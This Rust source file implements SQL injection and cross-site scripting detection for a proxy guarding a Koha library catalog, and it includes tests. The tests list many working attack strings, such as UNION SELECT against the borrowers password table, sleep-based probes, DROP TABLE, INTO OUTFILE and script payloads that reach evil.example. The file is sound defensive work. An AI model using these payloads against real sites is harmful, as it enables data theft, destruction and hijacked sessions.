//! Looks for SQL injection and cross-site scripting in what a visitor sends:
//! the page address, the query and submitted forms.
//!
//! A library catalog is full of words that look like code to an ordinary
//! filter: "European Union Select Committee", "JavaScript: The Good Parts",
//! `ti:"dune" and au:"herbert"`, `q=se,phr:"#3"`. So a word, a quote or a
//! comment sign on its own never counts here. Every pattern asks for the piece
//! of syntax that turns the words into an attack.

use crate::proxy::{Body, BoxError};
use crate::util::url_decode;
use http::{HeaderMap, Method, header};
use http_body_util::BodyExt;
use regex::bytes::{Regex, RegexBuilder, RegexSet, RegexSetBuilder};
use std::sync::LazyLock;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Attack {
    Sql,
    Xss,
    /// See `probe`.
    Probe,
}

/// Which checks to run. Each has its own setting.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Kind {
    Injection,
    Probe,
}

impl Attack {
    /// The rule name in the logs.
    pub fn rule(self) -> &'static str {
        match self {
            Attack::Sql => "sql-injection",
            Attack::Xss => "xss",
            Attack::Probe => crate::probe::RULE,
        }
    }
}

/// Applied to lower-case text with comments and runs of blanks made one space.
const SQL: &[&str] = &[
    // UNION SELECT. The bare words are a parliamentary committee.
    r"\bunion[\s(]+(all|distinct)[\s(]+select\b",
    r"\bunion[\s(]+select[\s(]+(null\b|['@*~]|0x|\w+\(|-?\d+\s*(,|--|#|from\b))",
    r#"(['")]|(^|\s)-\d+)\s*\)*\s*union[\s(]+select\b"#,
    // Reading the database's own tables, or Koha's most sensitive ones.
    r"\bselect\b.{1,200}\bfrom[\s(`]+(\w+`?\.`?)?(information_schema|performance_schema|systempreferences|borrowers|borrower_password_recovery|api_keys|koha_plugin\w*)\b",
    r"\bselect\b.{1,200}\bfrom[\s(`]+mysql`?\.",
    r"\binformation_schema`?\s*\.",
    // Subqueries.
    r#"\(\s*select\s*[(@*'"]"#,
    r"\d\s*[=<>]+\s*\(\s*select\b",
    r"\b(exists|in|any|all)\s*\(\s*select\b.{1,200}\bfrom\b",
    r"\(\s*select\s+(\w+\(|\d+\s*(,|\)\s*[=<>]|from\s*\())",
    r"\bcase\s+when\b[^;]{0,120}[=<>][^;]{0,120}\bthen\b",
    // Functions used to stall, to force an error or to reach files.
    r#"\b(pg_)?sleep\s*\(\s*(\d{1,2}(\.\d+)?\s*[)*/+-]|0x|['"(]|if\b)"#,
    r"\bbenchmark\s*\(\s*\d+\s*,",
    r"\b(extractvalue|updatexml|load_file|group_concat|xp_cmdshell|gtid_subset|exp\(\s*~)\s*\(",
    r"\b(name_const|json_keys)\s*\(\s*[(\d]",
    r"\b(make_set|elt)\s*\(\s*-?\d+\s*[=<>]",
    r"\brlike\s*\(",
    r"\bprocedure\s+analyse\s*\(",
    r#"\bwaitfor\s+delay\s*['"]"#,
    r#"\binto\s+(outfile|dumpfile)\s*['"0]"#,
    r"\b(database|current_user|session_user|system_user)\(\s*\)",
    r"@@(global\.|session\.)?(version|datadir|hostname|basedir|secure_file_priv)",
    r"\b(ascii|ord|mid|substr|substring|length|hex)\(\s*(\(|select\b|database\b|user\(|version\(|@@|password\b|userid\b)",
    r#"\b(concat|concat_ws)\(\s*(0x|char\(|\(|')"#,
    r"\bchar\(\s*\d+(\s*,\s*\d+)+\s*\)",
    // A second statement.
    r"\bdrop\s+table\s+(if\s+exists\s+)?`?\w+`?\s*(;|--|#)",
    r";\s*(drop|truncate|alter|create)\s+(table|database|user|view|trigger)\s+(if\s+(not\s+)?exists\s+)?`?\w+`?",
    r";\s*delete\s+from\s+`?\w+`?\s*(where\b|;|--|#|$)",
    r";\s*insert\s+into\s+`?\w+`?\s*(\(|values\b|select\b|set\b)",
    r";\s*update\s+`?\w+`?\s+set\s+`?\w+`?\s*=",
    // Breaking out of a quoted value.
    r"'\s*\)*\s*(or|and|xor|\|\||&&)[\s(]+(not[\s(]+)?(1|true)\s*\)*\s*(--|#|$)",
    r#""\s*\)*\s*(or|and|xor|\|\||&&)[\s(]+(not[\s(]+)?(1|true)\s*\)*\s*(--|#)"#,
    r"'\s*(or|and|xor|\|\||&&)\s*''\s*[-&^*=|<>]",
    r"'\s*\)*\s*(--|#)[\s-]*$",
    r#"['"]\s*\)*\s*(order|group)\s+by\s+\d+"#,
    r"\b(order|group)\s+by\s+\d+\s*(--|#)",
    r"'\s*\|\|\s*'?\s*\(?\s*(select|chr|utl_|dbms_)\b",
];

/// `or 1=1`, `and 'a'='a'`, `|| 5>4`: comparing two fixed values. A search
/// such as `ti="dune" and au="herbert"` has a field name on the left.
const TAUTOLOGY: &str = concat!(
    r#"(^|[\s'")\d;])(or|and|xor|having|where|\|\||&&)[\s(]*(not[\s(]+)?"#,
    r#"("#,
    r#"-?\d+[\s)]*(=|<=>|<>|!=|<|>|\blike\b|\brlike\b)[\s(]*-?\d+"#,
    r#"|'[^']{0,40}'[\s)]*(=|<=>|<>|!=|<|>|\blike\b|\brlike\b)[\s(]*'"#,
    r#"|"[^"]{0,40}"[\s)]*(=|<=>|<>|!=)[\s(]*""#,
    r#")"#
);

const EVENTS: &str = r"on(error|load\w*|unload|(dbl|aux)?click|focus(in|out)?|blur|mouse\w+|key(down|up|press)|pointer\w+|touch\w+|animation\w+|transition\w+|toggle|before\w+|after\w+|begin|end|repeat|start|finish|bounce|wheel|scroll\w*|drag\w*|drop|input|invalid|change|submit|reset|select\w*|search|copy|cut|paste|resize|contextmenu|hashchange|message|page(show|hide)|popstate|show|play\w*|canplay\w*|time\w+|progress|securitypolicyviolation|formdata|cancel|close)";

/// Applied to lower-case text, as sent and with HTML entities decoded.
static XSS_PATTERNS: LazyLock<Vec<String>> = LazyLock::new(|| {
    vec![
        // Tags that run code or load something. `<b>` and `<i>` are harmless.
        r"</?(script|iframe|frame|frameset|object|embed|applet|svg|math|meta|base|link|style|form|template|marquee|noscript|portal|foreignobject)([\s/>]|$)".into(),
        // Any tag with an event handler.
        r#"<[a-z!?/][^>]*[\s/"'`]on[a-z]{3,40}\s*="#.into(),
        // Out of an attribute's quotes and into a new event handler.
        format!(r#"["'][^<>]{{0,200}}?[\s/"']{EVENTS}\s*="#),
        r"<[a-z][^>]*\ssrcdoc\s*=".into(),
        r"\bdata:\s*text/(html|xml)\s*[,;]".into(),
        // Out of a script's quotes and into a call.
        r#"["'`][\s)}\]]*[;,+*/|&^?:-]+\s*(window\.|top\.|self\.|parent\.|globalthis\.)?(alert|confirm|prompt|eval|settimeout|setinterval|fetch|import|atob|function)\s*[(`]"#.into(),
        r"\$\{\s*(alert|confirm|prompt|eval|fetch)\s*[(`]".into(),
        r"\bdocument\s*(\.\s*cookie\b|\[)".into(),
    ]
});

/// `javascript:` followed by code. Browsers skip line breaks and tabs inside
/// the word, so this one runs on text without them. "JavaScript: The Good
/// Parts" is a book.
const SCRIPT_URL: &str = r"\b(java|vb|live)script:\s?(//|/\*|void\b|[^\s]{0,80}?(\w[(`]|=|\b(document|window|location|self|top|this)\s*[.\[]))";

fn set(patterns: impl IntoIterator<Item = impl AsRef<str>>) -> RegexSet {
    RegexSetBuilder::new(patterns).unicode(false).dot_matches_new_line(true).build().expect("built-in patterns are valid")
}
fn one(pattern: &str) -> Regex {
    RegexBuilder::new(pattern).unicode(false).build().expect("built-in patterns are valid")
}

static SQL_SET: LazyLock<RegexSet> = LazyLock::new(|| set(SQL.iter().copied().chain([TAUTOLOGY])));
static XSS_SET: LazyLock<RegexSet> = LazyLock::new(|| set(XSS_PATTERNS.iter()));
static SCRIPT_URL_RE: LazyLock<Regex> = LazyLock::new(|| one(SCRIPT_URL));

/// Compiles the patterns at start rather than on the first visitor's request.
pub fn warm_up() {
    let _ = in_text("x' or \"<javascript:", Kind::Injection);
}

/// Lower case, `/* */` comments and runs of blanks as one space. MySQL runs
/// what is inside `/*! */`, so that is kept.
fn normalize_sql(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let push_space = |out: &mut String| {
        if !out.ends_with(' ') {
            out.push(' ');
        }
    };
    let mut rest = s;
    while let Some(c) = rest.chars().next() {
        if let Some(inner) = rest.strip_prefix("/*!") {
            push_space(&mut out);
            // The digits are a version number, as in /*!50000union*/.
            rest = inner.trim_start_matches(|c: char| c.is_ascii_digit());
        } else if let Some(inner) = rest.strip_prefix("/*") {
            push_space(&mut out);
            rest = inner.split_once("*/").map_or("", |(_, r)| r);
        } else if let Some(after) = rest.strip_prefix("*/") {
            push_space(&mut out);
            rest = after;
        } else {
            match c {
                '\0' => {}
                // A lone %A0 arrives as U+FFFD; MySQL takes it for a blank.
                c if c.is_whitespace() || c.is_control() || c == '\u{fffd}' => push_space(&mut out),
                c => out.push(c.to_ascii_lowercase()),
            }
            rest = &rest[c.len_utf8()..];
        }
    }
    out
}

/// `&lt;`, `&#60;`, `&#x3c`: the entities that hide markup.
fn decode_entities(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    let mut rest = s;
    while let Some(at) = rest.find('&') {
        out.push_str(&rest[..at]);
        let e = &rest[at + 1..];
        let named = [("lt", '<'), ("gt", '>'), ("quot", '"'), ("apos", '\''), ("colon", ':'), ("lpar", '('), ("tab", '\t'), ("newline", '\n'), ("amp", '&')]
            .into_iter()
            .find_map(|(n, c)| e.strip_prefix(n).map(|r| (c, r)));
        let numbered = || {
            let e = e.strip_prefix('#')?;
            let (digits, radix) = e.strip_prefix('x').map_or((e, 10), |h| (h, 16));
            let len = digits.bytes().take_while(|b| (*b as char).is_digit(radix)).count();
            let c = char::from_u32(u32::from_str_radix(&digits[..len], radix).ok()?)?;
            Some((c, &digits[len..]))
        };
        match named.or_else(numbered) {
            Some((c, r)) => {
                out.push(c.to_ascii_lowercase());
                rest = r.strip_prefix(';').unwrap_or(r);
            }
            None => {
                out.push('&');
                rest = e;
            }
        }
    }
    out.push_str(rest);
    out
}

fn is_xss(s: &str) -> bool {
    let hit = |t: &str| {
        XSS_SET.is_match(t.as_bytes()) || (t.contains("script") || t.contains(['\t', '\r', '\n'])) && {
            let joined: String = t.chars().filter(|c| !c.is_control()).collect();
            SCRIPT_URL_RE.is_match(joined.as_bytes())
        }
    };
    // Every pattern needs one of these.
    if !s.contains(['<', '"', '\'', '`', ':', '&', '$', '.', '[']) {
        return false;
    }
    let lower: String = s.chars().filter(|c| *c != '\0').map(|c| c.to_ascii_lowercase()).collect();
    hit(&lower) || lower.contains('&') && hit(&decode_entities(&lower))
}

/// Checks one decoded value.
fn in_text(text: &str, kind: Kind) -> Option<Attack> {
    if kind == Kind::Probe {
        return crate::probe::in_text(text).then_some(Attack::Probe);
    }
    // Too short to hold any of the patterns, like most record numbers.
    if text.len() < 5 {
        return None;
    }
    if is_xss(text) {
        return Some(Attack::Xss);
    }
    SQL_SET.is_match(normalize_sql(text).as_bytes()).then_some(Attack::Sql)
}

/// Checks a value as decoded once, and again for each further layer of
/// percent-encoding, such as a search address carried in a `return` field.
fn in_value(raw: &str, kind: Kind) -> Option<Attack> {
    let mut text = url_decode(raw);
    for _ in 0..3 {
        if let Some(a) = in_text(&text, kind) {
            return Some(a);
        }
        if !text.contains('%') {
            return None;
        }
        let next = url_decode(&text);
        if next == text {
            return None;
        }
        text = next;
    }
    in_text(&text, kind)
}

/// A password may hold any characters, and Koha never puts one in a page.
fn is_password(name: &str) -> bool {
    matches!(name, "password" | "login_password" | "password1" | "password2" | "newpassword" | "confirmpassword" | "currentpassword" | "borrower_password" | "borrower_password2" | "Newkey" | "Confirm" | "Oldkey")
}

/// URL-encoded fields: a query string or an ordinary form.
fn in_fields(fields: &str, kind: Kind) -> Option<Attack> {
    fields.split('&').filter(|kv| !kv.is_empty()).find_map(|kv| {
        let (k, v) = kv.split_once('=').unwrap_or((kv, ""));
        let password = is_password(&url_decode(k)) && !v.contains(';');
        in_value(k, kind).or_else(|| if password { None } else { in_value(v, kind) })
    })
}

/// Checks the page address and the query.
pub fn in_address(path: &str, query: &str, kind: Kind) -> Option<Attack> {
    let in_path = match kind {
        Kind::Injection => in_value(path, kind),
        Kind::Probe => crate::probe::in_path(path).then_some(Attack::Probe),
    };
    in_path.or_else(|| in_fields(query, kind))
}

/// A form sent in parts. Uploaded files are skipped, but not their names.
/// None when the body can't be taken apart.
fn in_parts(body: &str, content_type: &str, kind: Kind) -> Option<Option<Attack>> {
    let at = content_type.to_ascii_lowercase().find("boundary=")? + "boundary=".len();
    let boundary = &content_type[at..];
    let boundary = boundary.strip_prefix('"').unwrap_or(boundary).split(['"', ';', ',']).next()?.trim_end();
    if boundary.is_empty() {
        return None;
    }
    let mark = format!("--{boundary}");
    let mut parts = body.split(mark.as_str());
    let before = parts.next()?;
    let mut any = false;
    for part in parts {
        if part.starts_with("--") {
            return any.then(|| in_text(before, kind).or_else(|| in_text(part, kind)));
        }
        let (head, value) = part.split_once("\r\n\r\n").or_else(|| part.split_once("\n\n"))?;
        any = true;
        let mut lines = head.lines().filter(|l| l.get(..20).is_some_and(|k| k.eq_ignore_ascii_case("content-disposition:")));
        // Koha takes a part for a file only when this line gives it a name.
        let line = lines.next().filter(|_| lines.next().is_none()).unwrap_or("");
        let lower = line.to_ascii_lowercase();
        let field = |key: &str| {
            let v = &line[lower.find(key)? + key.len()..];
            Some(v.strip_prefix('"').map_or_else(|| v.split(';').next().unwrap_or(""), |q| q.split('"').next().unwrap_or("")))
        };
        let name = field(" name=").unwrap_or("");
        let file = field(" filename=").is_some_and(|f| !f.trim().is_empty());
        let hit = in_text(head, kind).or_else(|| if file || is_password(name) { None } else { in_value_plain(value.trim_end_matches(['\r', '\n']), kind) });
        if hit.is_some() {
            return Some(hit);
        }
    }
    any.then_some(None)
}

/// Like [`in_value`] for text that was not percent-encoded to begin with.
fn in_value_plain(text: &str, kind: Kind) -> Option<Attack> {
    in_text(text, kind).or_else(|| if text.contains('%') { in_value(text, kind) } else { None })
}

fn in_json(v: &serde_json::Value, kind: Kind) -> Option<Attack> {
    use serde_json::Value::*;
    match v {
        String(s) => in_value_plain(s, kind),
        Array(a) => a.iter().find_map(|v| in_json(v, kind)),
        Object(o) => o.iter().find_map(|(k, v)| in_text(k, kind).or_else(|| if is_password(k) { None } else { in_json(v, kind) })),
        _ => None,
    }
}

fn in_body(bytes: &[u8], content_type: &str, kind: Kind) -> Option<Attack> {
    let ctype = content_type.trim().to_ascii_lowercase();
    if ctype.contains("json")
        && let Ok(v) = serde_json::from_slice(bytes)
    {
        return in_json(&v, kind);
    }
    let text = String::from_utf8_lossy(bytes);
    if ctype.starts_with("multipart/") {
        return in_parts(&text, content_type, kind).unwrap_or_else(|| in_text(&text, kind));
    }
    in_fields(&text, kind)
}

/// Reads a submitted form, runs the wanted checks on it, and hands the body back whole. A body
/// over `max` is passed on unread: the proxy refuses those.
pub async fn look(method: &Method, headers: &HeaderMap, mut body: Body, max: usize, kinds: &[Kind]) -> Result<(Vec<Attack>, Body), BoxError> {
    use hyper::body::Body as _;
    if kinds.is_empty() || matches!(*method, Method::GET | Method::HEAD) || body.is_end_stream() || body.size_hint().lower() > max as u64 {
        return Ok((Vec::new(), body));
    }
    let mut seen = Vec::new();
    while let Some(frame) = body.frame().await {
        if let Ok(data) = frame?.into_data() {
            seen.extend_from_slice(&data);
        }
        if seen.len() > max {
            return Ok((Vec::new(), crate::login::resume(seen, body)));
        }
    }
    let content_type = headers.get(header::CONTENT_TYPE).and_then(|v| v.to_str().ok()).unwrap_or("").to_string();
    let bytes = bytes::Bytes::from(seen);
    // A big form takes a while to go through; other visitors shouldn't wait.
    let hits = if bytes.len() > 64 * 1024 {
        let (copy, kinds) = (bytes.clone(), kinds.to_vec());
        tokio::task::spawn_blocking(move || kinds.iter().filter_map(|k| in_body(&copy, &content_type, *k)).collect()).await?
    } else {
        kinds.iter().filter_map(|k| in_body(&bytes, &content_type, *k)).collect()
    };
    Ok((hits, crate::proxy::full(bytes)))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn in_address(path: &str, query: &str) -> Option<Attack> {
        super::in_address(path, query, Kind::Injection)
    }
    fn in_body(bytes: &[u8], content_type: &str) -> Option<Attack> {
        super::in_body(bytes, content_type, Kind::Injection)
    }

    fn enc(s: &str) -> String {
        s.bytes().map(|b| if b.is_ascii_alphanumeric() { (b as char).to_string() } else { format!("%{b:02X}") }).collect()
    }
    fn query(value: &str) -> Option<Attack> {
        in_address("/cgi-bin/koha/opac-search.pl", &format!("idx=kw&q={}&weight_search=1", enc(value)))
    }

    /// What readers really type and what the catalog's own links hold.
    #[test]
    fn catalog_searches_are_left_alone() {
        for q in [
            "se,phr:\"#3\"",
            "(su-to:\"World War, 1939-1945\") and (au,wrdl:O'Brien) not itype:DVD",
            "ti:\"dune\" and au:\"herbert\"",
            "ti=\"dune\" and au=\"herbert\" or su=\"desert\"",
            "ti='dune' or au='herbert'",
            "(ti:cats OR ti:dogs) AND yr,st-numeric=2010-2020",
            "kw,wrdl: union and su,wrdl: labor",
            "yr,st-numeric,ge=2000 and yr,st-numeric,le=2010",
            "an:1234 or an:5678",
            "European Union Select Committee, fifth report",
            "union select committee 2010",
            "Report of the Union Select Committee from the House of Lords",
            "\"European Union\" select committee",
            "select poems from the union",
            "(select letters from Italy)",
            "The Borrowers",
            "select stories from The Borrowers",
            "Sleep (1963)",
            "sleep (a novel)",
            "The big sleep",
            "ti=(select poems)",
            "ti:\"dune\" or \"\"",
            "1 or 2 grade readers",
            "2 + 2 = 5",
            "Catch-22 and 1984",
            "Drop table saw projects",
            "Insert into the tale; update your home",
            "Learning SQL: select, insert, update and delete",
            "Group by 10 / order by phone",
            "How to order by 1950 catalog",
            "In case when you wake then call me",
            "AC/DC -- rock 'n' roll",
            "United States -- History -- Civil War, 1861-1865",
            "\"Girls\" -- Fiction",
            "rock 'n' roll # 1",
            "Ocean's 11 and Ocean's 12",
            "'Tis or 'twas",
            "JavaScript: The Good Parts",
            "JavaScript: the definitive guide (6th ed.)",
            "javascript:novice to ninja",
            "ti:javascript: a primer",
            "HTML & CSS: design and build <websites>",
            "a < b and c > d",
            "C++ / C# in depth",
            "C# <T> generics",
            "Alert (1995 film)",
            "\"Alert!\" (magazine)",
            "On error; on load",
            "one=\"two\" on=\"three\"",
            "I <3 books",
            "<b>note</b> in <i>italics</i><br />",
            "https://catalog.example.org/cgi-bin/koha/opac-search.pl?q=ti%3A%22dune%22&limit=itype%3ABK",
            "{\"me.title\":{\"-like\":\"%dune%\"},\"-or\":[{\"id\":1},{\"id\":2}]}",
            "100% wool",
            "\u{65e5}\u{672c}\u{8a9e} \u{ab}l'\u{e9}t\u{e9}\u{bb}",
        ] {
            assert_eq!(query(q), None, "{q}");
        }
        assert_eq!(in_address("/cgi-bin/koha/opac-search.pl", "q=se,phr:%22%233%22&limit=mc-itype,phr:BK&sort_by=pubdate_dsc&count=20&offset=40"), None);
        assert_eq!(in_address("/cgi-bin/koha/opac-search.pl", "do=Search&idx=ti&q=o'neill&op=and&idx=au&q=&limit-yr=1999-2004"), None);
    }

    #[test]
    fn sql_injection_is_found() {
        for q in [
            "1' OR '1'='1",
            "1' or 1=1-- -",
            "x\" or \"a\"=\"a",
            "1) and (1=1",
            "1 AND 4567=4567",
            "1 or 2>1",
            "admin'--",
            "x' or ''-'",
            "\" or true-- ",
            "1 and 5=(select 5)",
            "1 and exists(select * from items)",
            "1 rlike (select 1)",
            "1 and elt(3=3,1)",
            "admin' #",
            "' or true--",
            "-1 union select 1,2,3",
            "1 UNION/**/SELECT/**/null,null",
            "1 /*!50000UNION*/ /*!50000SELECT*/ 1,2",
            "1\nunion\tall\u{a0}select userid,password from borrowers",
            "1 union select password from borrowers",
            "x' union select userid from koha_main.borrowers",
            "(select value from systempreferences limit 1)",
            "1 and (select 1 from(select count(*),concat(0x7e,version()))x)",
            "1 AND (SELECT 1234 FROM (SELECT(SLEEP(5)))abcd)",
            "1 and sleep(5)",
            "1;select pg_sleep(5)",
            "1' and sleep(5-(if(1=1,0,5)))",
            "1 or benchmark(5000000,md5(1))",
            "1 and extractvalue(1,concat(0x7e,database()))",
            "1; drop table borrowers",
            "x'; DROP TABLE items;--",
            "1; update borrowers set flags=1",
            "1' order by 10-- -",
            "1 order by 3#",
            "1 and ascii(substr(password,1,1))>64",
            "case when (1=1) then 1 else 2 end",
            "1 union select table_name from information_schema.tables",
            "1' into outfile '/var/www/x.php",
        ] {
            assert_eq!(query(q), Some(Attack::Sql), "{q}");
        }
    }

    #[test]
    fn scripts_are_found() {
        for q in [
            "<script>alert(1)</script>",
            "\"><ScRiPt src=//evil.example/x.js>",
            "<scr\0ipt>alert(1)</script>",
            "<img src=x onerror=alert(1)>",
            "<img/src=x/onerror=alert(1)>",
            "<svg\nonload=alert(1)>",
            "<b onsomethingnew=alert(1)>",
            "<x onpointerrawupdate=alert(1)>",
            "\" autofocus onfocus=alert(1) x=\"",
            "' onmouseover='alert(1)",
            "javascript:alert(1)",
            "java\tscript:alert(document.domain)",
            "javascript:document.location='//evil.example'",
            "javascript&colon;alert(1)",
            "&#106;avascript:alert(1)",
            "';alert(1)//",
            "\"-prompt`1`-\"",
            "</title><iframe src=//evil.example>",
            "<a href=data:text/html,x>",
            "&lt;script&gt;alert(1)&lt;/script&gt;",
        ] {
            assert_eq!(query(q), Some(Attack::Xss), "{q}");
        }
    }

    #[test]
    fn hiding_places_are_looked_into() {
        let xss = "<script>alert(1)</script>";
        assert_eq!(in_address("/cgi-bin/koha/opac-main.pl/%22%3E%3Cscript%3Ealert(1)", ""), Some(Attack::Xss));
        assert_eq!(in_address("/", &format!("{}=1", enc(xss))), Some(Attack::Xss), "in a field's name");
        assert_eq!(in_address("/", &format!("q={}", enc(&enc(xss)))), Some(Attack::Xss), "encoded twice");
        assert_eq!(in_address("/", "q=1'+or+'1'='1"), Some(Attack::Sql), "plus signs for spaces");
        assert_eq!(in_address("/", "login_password=x;q=<script>"), Some(Attack::Xss), "after a semicolon");
        // A password is nobody's business.
        assert_eq!(in_address("/", &format!("login_userid=ann&login_password={}", enc("' or 1=1--"))), None);
    }

    #[test]
    fn forms_are_read_the_way_koha_reads_them() {
        let form = "application/x-www-form-urlencoded; charset=UTF-8";
        assert_eq!(in_body(b"title=Dune&note=Please+buy+%22Dune%22+%26+more", form), None);
        assert_eq!(in_body(b"title=%3Cscript%3E", form), Some(Attack::Xss));
        assert_eq!(in_body(b"title=%3Cscript%3E", ""), Some(Attack::Xss));
        assert_eq!(in_body(br#"{"q":"dune","ids":[1,2]}"#, "application/json"), None);
        assert_eq!(in_body(br#"{"a":{"b":["\u003cscript>"]}}"#, "application/json"), Some(Attack::Xss));
        assert_eq!(in_body(br#"{"a":"1 union select null"#, "application/json"), Some(Attack::Sql), "broken JSON is still read");

        let multi = "multipart/form-data; boundary=\"b0\"";
        let part = |disposition: &str, value: &str| format!("--b0\r\nContent-Disposition: form-data; {disposition}\r\n\r\n{value}\r\n--b0--\r\n");
        let check = |d: &str, v: &str| in_body(part(d, v).as_bytes(), multi);
        assert_eq!(check("name=\"title\"", "O'Brien or \"Dune\""), None);
        assert_eq!(check("name=\"title\"", "<script>"), Some(Attack::Xss));
        assert_eq!(check("name=\"f\"; filename=\"page.html\"", "<script>"), None, "an uploaded file");
        assert_eq!(check("name=\"f\"; filename=\"<script>.png\"", "x"), Some(Attack::Xss));
        // Not files to Koha, so not skipped.
        assert_eq!(check("name=\"q\"; filename=\"\"", "<script>"), Some(Attack::Xss));
        assert_eq!(check("name=\"q\"\r\nX-Note: a filename=b", "<script>"), Some(Attack::Xss));
        assert_eq!(in_body(b"--other\r\n\r\n<script>", multi), Some(Attack::Xss), "a wrong boundary");
    }

    #[tokio::test]
    async fn the_body_is_handed_back_whole() {
        use http_body_util::BodyExt;
        let mut h = HeaderMap::new();
        h.insert(header::CONTENT_TYPE, "application/x-www-form-urlencoded".parse().unwrap());
        // Padding does not push the attack out of sight.
        let long = format!("a={}&q=%3Cscript%3E", "x".repeat(300_000));
        for (text, max, hit) in [("q=dune", 1000, None), (long.as_str(), 1_000_000, Some(Attack::Xss)), (long.as_str(), 1000, None)] {
            let (got, body) = look(&Method::POST, &h, crate::proxy::full(text.to_string()), max, &[Kind::Injection]).await.unwrap();
            assert_eq!(got.first().copied(), hit);
            assert_eq!(body.collect().await.unwrap().to_bytes(), text.as_bytes());
        }
    }

    /// Tries lists from outside: SENTINEL_LINES=file cargo test lines -- --ignored --nocapture
    #[test]
    #[ignore]
    fn lines_from_a_file() {
        let text = std::fs::read(std::env::var("SENTINEL_LINES").unwrap()).unwrap();
        let text = String::from_utf8_lossy(&text);
        let (mut n, mut hits) = (0, 0);
        let start = std::time::Instant::now();
        let show = std::env::var("SHOW").unwrap_or_default();
        for l in text.lines().filter(|l| !l.trim().is_empty()) {
            n += 1;
            let h = query(l);
            hits += h.is_some() as usize;
            if (show == "hit") == h.is_some() && !show.is_empty() {
                println!("{} | {l}", h.map_or("-", Attack::rule));
            }
        }
        println!("{hits} of {n} flagged in {:?}", start.elapsed());
    }
}
